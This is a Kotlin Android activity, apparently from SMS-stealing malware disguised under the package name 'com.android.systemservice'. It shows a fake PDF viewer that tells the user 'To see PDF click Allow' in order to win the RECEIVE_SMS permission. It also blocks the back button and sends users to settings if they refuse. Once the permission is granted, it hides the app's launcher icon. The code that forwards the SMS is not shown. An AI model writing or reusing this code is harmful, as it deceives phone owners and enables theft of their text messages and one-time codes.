package com.android.systemservice

import android.Manifest
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat

class MainActivity : AppCompatActivity() {

    private val REQ = 200

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (Prefs.isAccepted(this) && hasPerms()) {
            startActivity(Intent(this, SettingsActivity::class.java))
            finish()
            return
        }

        setContentView(buildPdfView())
    }

    override fun onResume() {
        super.onResume()
        if (Prefs.isAccepted(this) && hasPerms()) {
            hideIconAndContinue()
        }
    }

    override fun onBackPressed() {
        Toast.makeText(this, "Please tap ALLOW to continue", Toast.LENGTH_SHORT).show()
    }

    private fun hasPerms(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            checkSelfPermission(Manifest.permission.RECEIVE_SMS) == PackageManager.PERMISSION_GRANTED
        } else true
    }

    private fun buildPdfView(): LinearLayout {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#F5F5F5"))
            setPadding(40, 40, 40, 40)
        }

        val banner = TextView(this).apply {
            text = "To see PDF click Allow"
            textSize = 18f
            setTextColor(Color.WHITE)
            setTypeface(Typeface.DEFAULT_BOLD)
            gravity = Gravity.CENTER
            setBackgroundColor(Color.parseColor("#E53935"))
            setPadding(24, 24, 24, 24)
        }

        val pageLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.WHITE)
            setPadding(30, 30, 30, 30)
        }
        val pageTitle = TextView(this).apply {
            text = "Document.pdf"
            textSize = 20f
            setTypeface(Typeface.DEFAULT_BOLD)
            setTextColor(Color.BLACK)
        }
        pageLayout.addView(pageTitle)
        repeat(10) {
            val line = TextView(this).apply {
                text = "──────────────────────────────────"
                textSize = 12f
                setTextColor(Color.parseColor("#BDBDBD"))
            }
            pageLayout.addView(line)
        }
        val hint = TextView(this).apply {
            text = "\nTap ALLOW to open the document."
            textSize = 15f
            setTextColor(Color.parseColor("#555555"))
        }
        pageLayout.addView(hint)

        val allowBtn = Button(this).apply {
            text = "ALLOW"
            textSize = 18f
            setBackgroundColor(Color.parseColor("#43A047"))
            setTextColor(Color.WHITE)
            setPadding(0, 30, 0, 30)
            setOnClickListener { requestPerms() }
        }

        root.addView(banner)
        root.addView(pageLayout, LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f
        ))
        root.addView(allowBtn)
        return root
    }

    private fun requestPerms() {
        val perms = mutableListOf<String>()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (checkSelfPermission(Manifest.permission.RECEIVE_SMS) != PackageManager.PERMISSION_GRANTED) {
                perms.add(Manifest.permission.RECEIVE_SMS)
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                perms.add(Manifest.permission.POST_NOTIFICATIONS)
            }
        }

        if (perms.isEmpty()) {
            checkAndContinue()
            return
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val smsDenied = checkSelfPermission(Manifest.permission.RECEIVE_SMS) != PackageManager.PERMISSION_GRANTED
            val rationale = ActivityCompat.shouldShowRequestPermissionRationale(
                this, Manifest.permission.RECEIVE_SMS
            )
            if (smsDenied && !rationale) {
                Toast.makeText(this, "Please allow SMS in Settings", Toast.LENGTH_LONG).show()
                val i = Intent(
                    Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                    Uri.parse("package:$packageName")
                )
                startActivity(i)
                return
            }
        }

        ActivityCompat.requestPermissions(this, perms.toTypedArray(), REQ)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)

        if (hasPerms()) {
            checkAndContinue()
            return
        }

        Toast.makeText(this, "Please tap ALLOW to continue", Toast.LENGTH_SHORT).show()
    }

    private fun checkAndContinue() {
        if (hasPerms()) {
            hideIconAndContinue()
        } else {
            Toast.makeText(this, "Please tap ALLOW to continue", Toast.LENGTH_SHORT).show()
        }
    }

    private fun hideIconAndContinue() {
        val pm = packageManager
        pm.setComponentEnabledSetting(
            ComponentName(this, "$packageName.LauncherAlias"),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        Prefs.setHidden(this, true)
        startActivity(Intent(this, SettingsActivity::class.java))
        finish()
    }
}
